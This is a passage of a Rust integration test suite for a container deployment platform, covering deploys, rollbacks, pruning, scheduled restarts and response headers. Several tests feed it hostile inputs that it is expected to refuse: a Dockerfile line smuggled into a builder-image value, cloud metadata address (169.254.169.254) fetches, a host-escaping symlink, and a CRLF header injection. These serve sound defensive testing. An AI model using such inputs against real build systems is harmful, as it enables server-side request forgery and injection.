    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), &first).await;
    assert_eq!((&body["vars"]["ROLL_GIT_COMMIT"], &body["vars"]["ROLL_GIT_BRANCH"]), (&json!("a1a1a1a1a1a1"), &json!("main")), "{body}");
    assert!(w.fake.instances(&id).iter().any(|(n, ..)| body["vars"]["ROLL_INSTANCE"] == n.as_str()), "{body}");
    let (_, log) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys/{first}/logs"), None).await;
    assert!(log.as_array().unwrap().iter().any(|l| l["text"].as_str().unwrap().contains("generated Dockerfile")), "the build log shows the Dockerfile");
    // Its cache mounts are its own (another service's build can't name them, and the log
    // doesn't), until a deploy without the cache starts them afresh.
    let ns = |df: &str| df.split(",id=").skip(1).find_map(|r| r.split_once('-').filter(|(n, _)| n.len() == 16).map(|(n, _)| n.to_string()));
    let (no_cache, df) = w.fake.built.lock().last().cloned().unwrap();
    let first_ns = ns(&df).unwrap_or_else(|| panic!("{df}"));
    assert!(!no_cache && !log.to_string().contains(&first_ns) && df.contains("ARG ROLL_LAYERS"), "{df}");
    let base = format!("/v1/apps/services/{id}/environments/production/deploys");
    let (_, d) = call(&w.api, "POST", &base, Some(json!({"no_cache": true}))).await;
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let (no_cache, df) = w.fake.built.lock().last().cloned().unwrap();
    assert!(no_cache && ns(&df).is_some_and(|n| n != first_ns), "{df}");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"no_cache": true, "image": "nginx:1.27"}))).await.0, StatusCode::BAD_REQUEST, "an image has no build");
    // A root reached through a symlink in the pushed tree would build from the host: refused.
    let host = tempfile::tempdir().unwrap();
    std::fs::create_dir(host.path().join("app")).unwrap();
    std::fs::write(host.path().join("app/package.json"), r#"{"scripts":{"start":"node host.js"}}"#).unwrap();
    w.code.files.lock().insert("web".into(), format!("symlink:{}", host.path().display()));
    let (st, v) = call(&w.api, "POST", "/v1/apps/plan", Some(json!({"repo": "acme/site", "root": "web/app"}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{v}");
    w.code.files.lock().remove("web");
    // A push to main deploys it.
    w.code.push("b2b2b2b2b2b2", "second", &[("server.js", "require('http') // v2")]);
    let mut d2 = Value::Null;
    for _ in 0..500 {
        let (_, all) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys"), None).await;
        if let Some(d) = all.as_array().unwrap().iter().find(|d| d["revision"] == "b2b2b2b2b2b2") {
            d2 = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(d2["status"], "active", "{d2}");
    assert_eq!(d2["trigger"], "push");
    assert_eq!(d2["actor"], "git:Ada Lovelace", "a push names its commit's author, as the commit claims it");
    assert_eq!(settled(&w, &id, "production", &first).await["status"], "inactive");
    // A push whose message says `[skip ci]` isn't deployed, and the timeline says why.
    w.code.push("c3c3c3c3c3c3", "docs: a typo\n\n[skip ci]", &[("README.md", "hi")]);
    let skipped = get_until(&w.api, &format!("/v1/apps/services/{id}/activity?all=1"), |a| a.as_array().is_some_and(|a| a.iter().any(|e| e["kind"] == "deploy.skipped"))).await;
    assert!(skipped.to_string().contains("c3c3c3c3c3c3"), "{skipped}");
    let (_, all) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys"), None).await;
    assert!(!all.to_string().contains("c3c3c3c3c3c3"), "{all}");
    // A rollback runs the old image again: no build.
    let builds = Fake::count(&w.fake.counts.builds);
    let (st, rb) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys/{first}/rollback"), None).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{rb}");
    let rb = settled(&w, &id, "production", rb["id"].as_str().unwrap()).await;
    assert_eq!((rb["status"].as_str(), rb["rollback_of"].as_str(), rb["image"].clone()), (Some("active"), Some(first.as_str()), d1["image"].clone()));
    assert_eq!(Fake::count(&w.fake.counts.builds), builds);
    // The rollback holds pushes (a_rollback_holds_the_next_push_until_deploys_resume): resumed.
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/production"), Some(json!({"held": false}))).await.0, StatusCode::OK);
    // Watching web/: a push elsewhere in the monorepo isn't deployed, one into web/ is.
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"build": {"target": "--no-cache"}}))).await.0, StatusCode::BAD_REQUEST, "a stage's name, never a flag");
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"build": {"watch": ["web/**"]}}))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let count = || async { call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys"), None).await.1.as_array().unwrap().len() };
    let before = count().await;
    w.code.push("c3c3c3c3c3c3", "api only", &[("api/main.go", "package main")]);
    w.code.push("d4d4d4d4d4d4", "the site", &[("web/index.js", "v4")]);
    let mut seen = Vec::new();
    for _ in 0..500 {
        let (_, all) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys"), None).await;
        seen = all.as_array().unwrap().iter().map(|d| d["revision"].as_str().unwrap_or("").to_string()).collect();
        if seen.iter().any(|r| r == "d4d4d4d4d4d4") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(seen.iter().any(|r| r == "d4d4d4d4d4d4") && !seen.iter().any(|r| r == "c3c3c3c3c3c3"), "{seen:?}");
    assert_eq!(count().await, before + 1);
    // A workspace package watching its own folder also follows the packages its build uses
    // (Vercel's affected projects): a push into one it depends on deploys it, one into another
    // package doesn't.
    w.code.push("e5e5e5e5e5e5", "a workspace", &[
        ("package.json", r#"{"private":true,"workspaces":["apps/*","packages/*"]}"#),
        ("package-lock.json", "{}"),
        ("apps/web/package.json", r#"{"name":"web","scripts":{"start":"node index.js"},"dependencies":{"@acme/ui":"*"}}"#),
        ("apps/web/index.js", "v1"),
        ("packages/ui/package.json", r#"{"name":"@acme/ui"}"#),
        ("packages/other/package.json", r#"{"name":"@acme/other"}"#),
    ]);
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "web", "source": {"kind": "repo", "repo": "acme/site", "root": "apps/web"}, "build": {"watch": ["apps/web/**"]} }))).await;
    let web = svc["id"].as_str().unwrap_or_else(|| panic!("{svc}")).to_string();
    let d = settled(&w, &web, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["plan"]["watch_derived"].clone()), (Some("active"), json!(["packages/ui/**", "package.json", "package-lock.json"])), "{d}");
    w.code.push("f6f6f6f6f6f6", "another package", &[("packages/other/x.js", "x")]);
    w.code.push("a7a7a7a7a7a7", "the ui", &[("packages/ui/button.js", "b")]);
    let revs = get_until(&w.api, &format!("/v1/apps/services/{web}/environments/production/deploys"), |a| a.to_string().contains("a7a7a7a7a7a7")).await;
    assert!(!revs.to_string().contains("f6f6f6f6f6f6"), "{revs}");
    // A project file's `branch` (roll up --all, the dashboard's import): set as it's made.
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "release", "source": {"kind": "repo", "repo": "acme/site"}, "branch": "release" }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{}/environments/production", svc["id"].as_str().unwrap()), None).await;
    assert_eq!(env["branch"], "release", "{env}");
    let (st, v) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "img", "source": {"kind": "image", "image": "nginx:1.27"}, "branch": "main" }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "a branch is a repo's: {v}");
}

/// Each environment keeps its newest built deployments to roll back to; older ones are pruned
/// (history only, their images gone unless another deployment runs the same one), a rollback to
/// one is refused with why, and the list pages back through all of them.
/// `builder = "buildpacks"`: the builder is asked for the lifecycle's build (the pinned
/// builder's phases as a step, the app on its run image) and the image deploys as any other; an
/// image setting that isn't one `FROM` word is refused, and so is a base on a private address or
/// one of roll apps' own images (another service's build), in a setting or a Dockerfile (#1515),
/// and a Dockerfile's `ADD` of a URL.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_buildpacks_service_builds_with_the_lifecycle() {
    let w = world().await;
    for image in [json!({"builder_image": "x\nRUN id"}), json!({"builder_image": "169.254.169.254/x"}), json!({"run_image": "roll-apps-abc:dep_1"})] {
        let mut build = json!({"builder": "buildpacks"});
        build.as_object_mut().unwrap().extend(image.as_object().unwrap().clone());
        let bad = json!({ "project": w.project, "name": "bp", "source": {"kind": "repo", "repo": "acme/site"}, "build": build });
        assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(bad)).await.0, StatusCode::BAD_REQUEST, "{image}");
    }
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "bp", "source": {"kind": "repo", "repo": "acme/site"}, "build": {"builder": "buildpacks"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["plan"]["provider"].as_str()), (Some("active"), Some("buildpacks")), "{d}");
    let (_, df) = w.fake.built.lock().last().cloned().unwrap();
    for line in [format!("FROM {} AS build", apps_build::buildpacks::BUILDER), "/cnb/lifecycle/builder -platform".into(), format!("FROM {}\n", apps_build::buildpacks::RUN_IMAGE), "ENTRYPOINT [\"/cnb/roll/start\"]".into()] {
        assert!(df.contains(&line), "no {line:?} in {df}");
    }
    // The tree's own Dockerfile on another service's image: its build fails before it runs.
    let builds = w.fake.built.lock().len();
    w.code.push("d0d0d0d0d0d0", "a base of another's", &[("Dockerfile", "FROM node:22 AS deps\nFROM roll-apps-abc:dep_1\nCOPY --from=deps /a /a\n")]);
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "df", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let d = settled(&w, svc["id"].as_str().unwrap(), "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert!(d["status"] == "failed" && d["error"].as_str().unwrap_or_default().contains("roll-apps-abc:dep_1 is one of roll apps' own images"), "{d}");
    assert!(w.fake.built.lock()[builds..].iter().all(|(_, df)| !df.contains("roll-apps-abc")), "never built");
    // An `ADD` of a URL, which BuildKit would fetch from the build server's network: the same.
    w.code.push("d1d1d1d1d1d1", "metadata", &[("Dockerfile", "FROM node:22\nADD http://169.254.169.254/x /x\n")]);
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "df2", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let d = settled(&w, svc["id"].as_str().unwrap(), "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert!(d["status"] == "failed" && d["error"].as_str().unwrap_or_default().contains("RUN curl -fsSLo"), "{d}");
    assert!(w.fake.built.lock()[builds..].iter().all(|(_, df)| !df.contains("169.254.169.254")), "never built");
}

/// A landing read only after a service was connected to its repo (it landed just before): the
/// service's own first deploy is of that revision, so the landing deploys nothing more.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_landing_just_before_a_service_is_made_deploys_it_once() {
    let w = world().await;
    let deploys = |id: &str| format!("/v1/apps/services/{id}/environments/production/deploys");
    let made = |name: &'static str| {
        let w = &w;
        async move {
            let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": name, "source": {"kind": "repo", "repo": "acme/site"} }))).await;
            assert_eq!(st, StatusCode::CREATED, "{svc}");
            svc
        }
    };
    // The landing follower is past its first look (it starts from the head then, so a push
    // before it would never be read).
    let a = made("a").await;
    let a = a["id"].as_str().unwrap().to_string();
    for _ in 0..1000 {
        if w.apps.store.get_state("landings").unwrap().is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(w.apps.store.get_state("landings").unwrap().is_some(), "the landing follower never took its first look");
    w.code.push("f0f0f0f0f0f0", "warm", &[]);
    get_until(&w.api, &deploys(&a), |d| d.as_array().is_some_and(|d| d.iter().any(|x| x["revision"] == "f0f0f0f0f0f0"))).await;
    // Landed, the service made, and only then the landing read.
    let landing = w.code.landings.lock().len() as i64 + 1;
    *w.code.head.lock() = ("e5e5e5e5e5e5".into(), "just landed".into());
    let svc = made("b").await;
    let id = svc["id"].as_str().unwrap().to_string();
    let rev = |sha: &str| Revision { sha: sha.into(), message: "just landed".into() };
    w.code.landings.lock().push(Landing { seq: landing, repo: "acme/site".into(), branch: "main".into(), revision: rev("e5e5e5e5e5e5"), author: None });
    let base = format!("/v1/apps/services/{id}/environments/production");
    get_until(&w.api, &format!("{base}/logs?q=e5e5e5e5e5e5%20not%20deployed%20again"), |l| l.as_array().is_some_and(|a| !a.is_empty())).await;
    let first = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((first["status"].as_str(), first["revision"].as_str()), (Some("active"), Some("e5e5e5e5e5e5")), "{first}");
    let (_, all) = call(&w.api, "GET", &deploys(&id), None).await;
    assert_eq!(all.as_array().unwrap().len(), 1, "one deployment: {all}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn old_deployments_are_pruned_past_what_an_environment_keeps() {
    let w = world_with(|c| {
        c.keep_deployments = 2;
        c.keep_recent = Duration::ZERO;
    })
    .await;
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    let id = svc["id"].as_str().unwrap_or_else(|| panic!("{svc}")).to_string();
    let base = format!("/v1/apps/services/{id}/environments/production/deploys");
    let mut deps = vec![svc["environments"][0]["latest"]["id"].as_str().unwrap().to_string()];
    settled(&w, &id, "production", &deps[0]).await;
    // Each built anew (the same tree's image would be reused otherwise).
    for _ in 0..3 {
        let (_, d) = call(&w.api, "POST", &base, Some(json!({"no_cache": true}))).await;
        let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
        assert_eq!(d["status"], "active", "{d}");
        deps.push(d["id"].as_str().unwrap().to_string());
    }
    let mut images = Vec::new();
    for d in &deps {
        images.push(call(&w.api, "GET", &format!("{base}/{d}"), None).await.1["image"].as_str().unwrap().to_string());
    }
    let (old0, old1, kept) = (images[0].clone(), images[1].clone(), images[2].clone());
    // Kept by age: none younger than its environment's keep_days is pruned.
    let env = format!("/v1/apps/services/{id}/environments/production");
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"keep_days": 1}))).await;
    assert!(st == StatusCode::OK && e["keep_days"] == 1, "{e}");
    w.apps.prune().await;
    assert!(w.fake.removed.lock().is_empty(), "a day's deployments kept");
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"keep_days": 0}))).await.0, StatusCode::BAD_REQUEST);
    call(&w.api, "PUT", &env, Some(json!({"keep_days": null}))).await;
    // A pinned one is never pruned, whatever its age.
    let (st, p) = call(&w.api, "POST", &format!("{base}/{}/pin", deps[1]), None).await;
    assert!(st == StatusCode::OK && p["pinned_at"].is_i64(), "{p}");
    w.apps.prune().await;
    let removed = w.fake.removed.lock().clone();
    assert!(removed.contains(&old0) && !removed.contains(&old1) && !removed.contains(&kept), "{removed:?}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/{}/pin", deps[0]), None).await.0, StatusCode::CONFLICT, "a pruned one has nothing to pin");
    let (_, d0) = call(&w.api, "GET", &format!("{base}/{}", deps[0]), None).await;
    assert!(d0["pruned_at"].is_i64(), "{d0}");
    let (st, r) = call(&w.api, "POST", &format!("{base}/{}/rollback", deps[0]), Some(json!({}))).await;
    assert_eq!(st, StatusCode::CONFLICT, "{r}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/{}/rollback", deps[2]), Some(json!({}))).await.0, StatusCode::ACCEPTED, "a kept one rolls back");
    // Paged back with `before`: every one, newest first.
    let (_, page) = call(&w.api, "GET", &base, None).await;
    let last = page.as_array().unwrap().last().unwrap()["created_at"].as_i64().unwrap();
    let (_, older) = call(&w.api, "GET", &format!("{base}?before={last}"), None).await;
    assert!(older.as_array().unwrap().is_empty() && page.as_array().unwrap().len() == 5, "{page}");
    // Pruned once: a second pass removes nothing again; unpinned, it's pruned as the rest are.
    w.apps.prune().await;
    assert_eq!(w.fake.removed.lock().len(), removed.len());
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/{}/pin", deps[1]), None).await.0, StatusCode::OK);
    w.apps.prune().await;
    assert!(w.fake.removed.lock().contains(&old1));
}

/// One instance is replaced on its own: a fresh one answers before it leaves, the others stay.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_instance_is_restarted_without_the_rest() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 2})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let running = |v: &Value| v["instances"].as_array().unwrap().iter().filter(|i| i["state"] == "running").map(|i| i["id"].as_str().unwrap().to_string()).collect::<Vec<_>>();
    let env = get_until(&w.api, &base, |v| running(v).len() == 2).await;
    let (old, kept) = (running(&env)[0].clone(), running(&env)[1].clone());
    let (st, after) = call(&w.api, "POST", &format!("{base}/instances/{old}/restart"), None).await;
    assert_eq!(st, StatusCode::OK, "{after}");
    let now = running(&after);
    assert!(!now.contains(&old) && now.contains(&kept) && now.len() == 2, "{now:?}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/instances/nope/restart"), None).await.0, StatusCode::NOT_FOUND);
    // One with a volume stops first: never two on the volume at once.
    let (svc, _) = image_service(&w, "db", json!({"port": 80, "min_instances": 1, "volume": {"mount": "/data", "size_gb": 1}})).await;
    let vid = svc["id"].as_str().unwrap().to_string();
    let vbase = format!("/v1/apps/services/{vid}/environments/production");
    let env = get_until(&w.api, &vbase, |v| running(v).len() == 1).await;
    let old = running(&env)[0].clone();
    let watch = {
        let (fake, vid, stop) = (w.fake.clone(), vid.clone(), Arc::new(std::sync::atomic::AtomicBool::new(false)));
        let seen = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let (s2, st2) = (seen.clone(), stop.clone());
        tokio::spawn(async move {
            while !st2.load(Ordering::SeqCst) {
                let n = fake.instances(&vid).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
                s2.fetch_max(n, Ordering::SeqCst);
                tokio::time::sleep(Duration::from_millis(1)).await;
            }
        });
        (seen, stop)
    };
    assert_eq!(call(&w.api, "POST", &format!("{vbase}/instances/{old}/restart"), None).await.0, StatusCode::OK);
    let after = get_until(&w.api, &vbase, |v| running(v).len() == 1).await;
    watch.1.store(true, Ordering::SeqCst);
    assert!(!running(&after).contains(&old), "{after}");
    assert_eq!(watch.0.load(Ordering::SeqCst), 1, "never two instances on the volume");
}

/// Restarts on a schedule (`run.restart_every_h`, Heroku's dyno cycling): once past the cadence
/// and its jitter, each instance is replaced once, one at a time with a fresh one answering first,
/// so the service never runs short; nothing goes while deploys are frozen; 5 and 169 are refused.
/// Instances a restarted rolld adopts keep their age (the runtime's start time), and all overdue
/// at once they still go one at a time.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn instances_are_replaced_on_a_schedule_one_at_a_time() {
    let mut w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 3, "max_instances": 8, "restart_every_h": 6})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    for h in [5, 169] {
        let (st, e) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"restart_every_h": h}}))).await;
        assert_eq!(st, StatusCode::BAD_REQUEST, "{h}: {e}");
    }
    let base = format!("/v1/apps/services/{id}/environments/production");
    let running = |v: &Value| v["instances"].as_array().unwrap().iter().filter(|i| i["state"] == "running").map(|i| i["id"].as_str().unwrap().to_string()).collect::<std::collections::BTreeSet<_>>();
    let first = running(&get_until(&w.api, &base, |v| running(v).len() == 3).await);
    let restarted = |a: &Value| a.as_array().unwrap().iter().filter(|e| e["kind"] == "audit.instance.restarted" && e["data"]["scheduled"] == true).map(|e| e["data"]["instance"].as_str().unwrap().to_string()).collect::<Vec<_>>();
    let activity = format!("/v1/apps/services/{id}/activity");
    let live = w.apps.load_live(&id, "production").await.unwrap();
    // Younger than 6 h: nothing is due.
    live.age(Duration::from_secs(5 * 3600));
    w.apps.cron_pass(code_sql::now_ms()).await;
    // Past 6 h plus the most jitter (a tenth), but frozen: still nothing.
    live.age(Duration::from_secs(3600 + 36 * 60 + 60));
    call(&w.api, "PUT", &base, Some(json!({"freeze": {"reason": "the launch"}}))).await;
    w.apps.cron_pass(code_sql::now_ms()).await;
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert!(restarted(&call(&w.api, "GET", &activity, None).await.1).is_empty());
    assert_eq!(running(&call(&w.api, "GET", &base, None).await.1), first);
    call(&w.api, "PUT", &base, Some(json!({"freeze": null}))).await;
    // Passes as fast as they come: one replacement at a time, never fewer than three serving.
    let (fake, sid, stop) = (w.fake.clone(), id.clone(), Arc::new(std::sync::atomic::AtomicBool::new(false)));
    let seen = Arc::new(Mutex::new((usize::MAX, 0usize)));
    let watch = {
        let (seen, stop) = (seen.clone(), stop.clone());
        tokio::spawn(async move {
            while !stop.load(Ordering::SeqCst) {
                let n = fake.instances(&sid).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
                {
                    let mut s = seen.lock();
                    *s = (s.0.min(n), s.1.max(n));
                }
                tokio::time::sleep(Duration::from_millis(1)).await;
            }
        })
    };
    let deadline = Instant::now() + Duration::from_secs(60);
    loop {
        w.apps.cron_pass(code_sql::now_ms()).await;
        if restarted(&call(&w.api, "GET", &activity, None).await.1).len() >= 3 || Instant::now() > deadline {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    // The fresh ones are young: more passes replace nothing.
    for _ in 0..5 {
        w.apps.cron_pass(code_sql::now_ms()).await;
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let env = get_until(&w.api, &base, |v| running(v).len() == 3).await;
    stop.store(true, Ordering::SeqCst);
    watch.await.unwrap();
    let mut each = restarted(&call(&w.api, "GET", &activity, None).await.1);
    each.sort();
    assert_eq!(each, first.iter().cloned().collect::<Vec<_>>(), "each replaced once");
    assert!(running(&env).is_disjoint(&first), "{env}");
    let (fewest, most) = *seen.lock();
    assert!(fewest >= 3 && most <= 4, "running: {fewest}–{most}");
    // rolld restarts with the three 7 h old: it adopts them with their processes' start times,
    // so all three are overdue at once, and still exactly one goes first.
    let second = running(&env);
    w.fake.age(&id, Duration::from_secs(7 * 3600));
    w.restart().await;
    // The new process owns nothing yet: its keeper takes the service (it has a floor) on its
    // first pass, as rolld's does at start, and only the owner loads live state.
    let deadline = Instant::now() + Duration::from_secs(30);
    while !w.apps.owns(&id) && Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let creates = Fake::count(&w.fake.counts.creates);
    w.apps.load_live(&id, "production").await.unwrap();
    assert_eq!(running(&call(&w.api, "GET", &base, None).await.1), second, "adopted");
    assert_eq!(Fake::count(&w.fake.counts.creates), creates, "adopted, not made again");
    // One pass with all three due: one goes (the next waits for another pass once it's drained).
    w.apps.cron_pass(code_sql::now_ms()).await;
    let deadline = Instant::now() + Duration::from_secs(30);
    while restarted(&call(&w.api, "GET", &activity, None).await.1).len() < 4 && Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let left = running(&get_until(&w.api, &base, |v| running(v).intersection(&second).count() < 3).await);
    assert_eq!(restarted(&call(&w.api, "GET", &activity, None).await.1).len(), 4, "one replaced first");
    assert_eq!(left.intersection(&second).count(), 2, "{left:?}");
}

/// An environment's own rules on its answers: headers by path (the app's own header of the same
/// name wins unless the rule replaces it; nothing that frames the answer or is roll's), HSTS by
/// default over HTTPS (Vercel's, Netlify's), snippets in its pages (Netlify's snippet injection)
/// and redirects answered before the app (Vercel's project redirects, the query kept).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_environments_headers_are_on_its_answers() {
    let w = world_with(|c| c.scheme = "https".into()).await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let base = format!("/v1/apps/services/{}/environments/production", svc["id"].as_str().unwrap());
    let (_, env) = call(&w.api, "GET", &base, None).await;
    assert_eq!(env["hsts"], json!({"max_age": 63072000}), "{env}");
    let hn = host(&env["url"]);
    let get = |path: &str| {
        let req = Request::builder().uri(path).header("host", hn.as_str()).body(Body::empty()).unwrap();
        w.public.clone().oneshot(req)
    };
    let h = |r: &axum::response::Response, k: &str| r.headers().get(k).map(|v| v.to_str().unwrap().to_string());
    assert_eq!(h(&get("/").await.unwrap(), "strict-transport-security").as_deref(), Some("max-age=63072000"), "HSTS by default");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"hsts": false}))).await.0, StatusCode::OK);
    assert_eq!(h(&get("/").await.unwrap(), "strict-transport-security"), None, "off");
    // Synced to another environment, off stays off (a PUT's null would be the default).
    let staging = base.replace("/production", "/staging");
    assert_eq!(call(&w.api, "PUT", &staging, Some(json!({}))).await.0, StatusCode::OK);
    let diff = call(&w.api, "GET", &format!("{staging}/diff?from=production"), None).await.1;
    let row = diff["settings"].as_array().unwrap().iter().find(|r| r["field"] == "hsts").cloned().unwrap_or_default();
    assert_eq!(row["put"], json!({"hsts": false}), "{diff}");
    let rules = json!([
        {"set": {"Strict-Transport-Security": "max-age=1", "Content-Type": "text/plain"}},
        {"path": "/api/*", "set": {"Cache-Control": "no-store", "Content-Type": "application/problem+json"}, "replace": true},
    ]);
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"hsts": null, "headers": rules}))).await;
    assert_eq!(st, StatusCode::OK, "{env}");
    assert_eq!(env["headers"][0]["set"]["strict-transport-security"], "max-age=1", "kept lower case: {env}");
    let r = get("/").await.unwrap();
    assert_eq!(h(&r, "strict-transport-security").as_deref(), Some("max-age=1"), "its own header wins over HSTS's");
    assert_eq!(h(&r, "content-type").as_deref(), Some("application/json"), "the app's own wins");
    assert_eq!(h(&r, "cache-control"), None, "not on this path");
    let r = get("/API/users").await.unwrap();
    assert_eq!((h(&r, "cache-control").as_deref(), h(&r, "content-type").as_deref()), (Some("no-store"), Some("application/problem+json")), "replaced");
    for bad in [json!({"set": {"Set-Cookie": "a=b"}}), json!({"set": {"X-Roll-Via": "x"}}), json!({"set": {"X-A": "a\r\nX-B: b"}}), json!({"path": "api", "set": {"X-A": "a"}})] {
        assert_eq!(call(&w.api, "PUT", &base, Some(json!({"headers": [bad.clone()]}))).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({"headers": null}))).await;
    assert!(env.get("headers").is_none(), "{env}");
    // Snippets: before `</head>` and `</body>` of a page (asked as a browser asks: compressed if
    // it may be, revalidating what it has), never in what isn't one.
    let text = |path: &str, accept: &str| {
        let r = Request::builder().uri(path).header("host", hn.as_str()).header("accept", accept).header("accept-encoding", "gzip, br").header("if-none-match", "\"old\"").body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move { String::from_utf8(public.oneshot(r).await.unwrap().into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap() }
    };
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"snippets": [{"at": "head", "html": "<meta name=x>"}, {"at": "body_end", "html": "<script>chat()</script>"}]}))).await;
    assert_eq!((st, e["snippets"].as_array().map(Vec::len)), (StatusCode::OK, Some(2)), "{e}");
    let page = text("/page", "text/html").await;
    assert!(page.contains("<meta name=x></head>") && page.contains("<script>chat()</script></body>"), "{page}");
    assert!(!text("/api", "application/json").await.contains("chat()"), "a page only");
    // Redirects: a rule roll doesn't take is refused by its line.
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"redirects": "/ok /fine\n/x /y 200"}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("line 2"), "{e}");
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"redirects": "/old /new 308\n/blog/* /posts/:splat"}))).await;
    assert_eq!((st, e["redirects"].as_str().map(|r| r.lines().count())), (StatusCode::OK, Some(2)), "{e}");
    let go = |path: &'static str| {
        let req = get(path);
        async move {
            let r = req.await.unwrap();
            (r.status(), r.headers().get("location").map(|v| v.to_str().unwrap().to_string()))
        }
    };
    assert_eq!(go("/old?a=1").await, (StatusCode::PERMANENT_REDIRECT, Some("/new?a=1".into())));
    assert_eq!(go("/blog/2026/hi").await, (StatusCode::MOVED_PERMANENTLY, Some("/posts/2026/hi".into())));
    assert_eq!(go("/elsewhere").await, (StatusCode::OK, None), "on to the app");
}

/// CSP reports (`csp_reports`): on, a policy that reports nowhere reports to roll, and only that
/// answer names roll's endpoint (one with its own report-to is kept, and names nothing of roll's);
/// both shapes of report are kept grouped, cut to origins and paths (an email in one folded), at
/// most 50 a body and 16 KiB, and only about the environment's own host; a directive's first
/// report is `alert.csp`, once.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn csp_reports_are_collected_and_grouped() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let base = format!("/v1/apps/services/{}/environments/production", svc["id"].as_str().unwrap());
    let hn = host(&svc["environments"][0]["url"]);
    let send = |method: &str, path: &str, ctype: &str, body: String| {
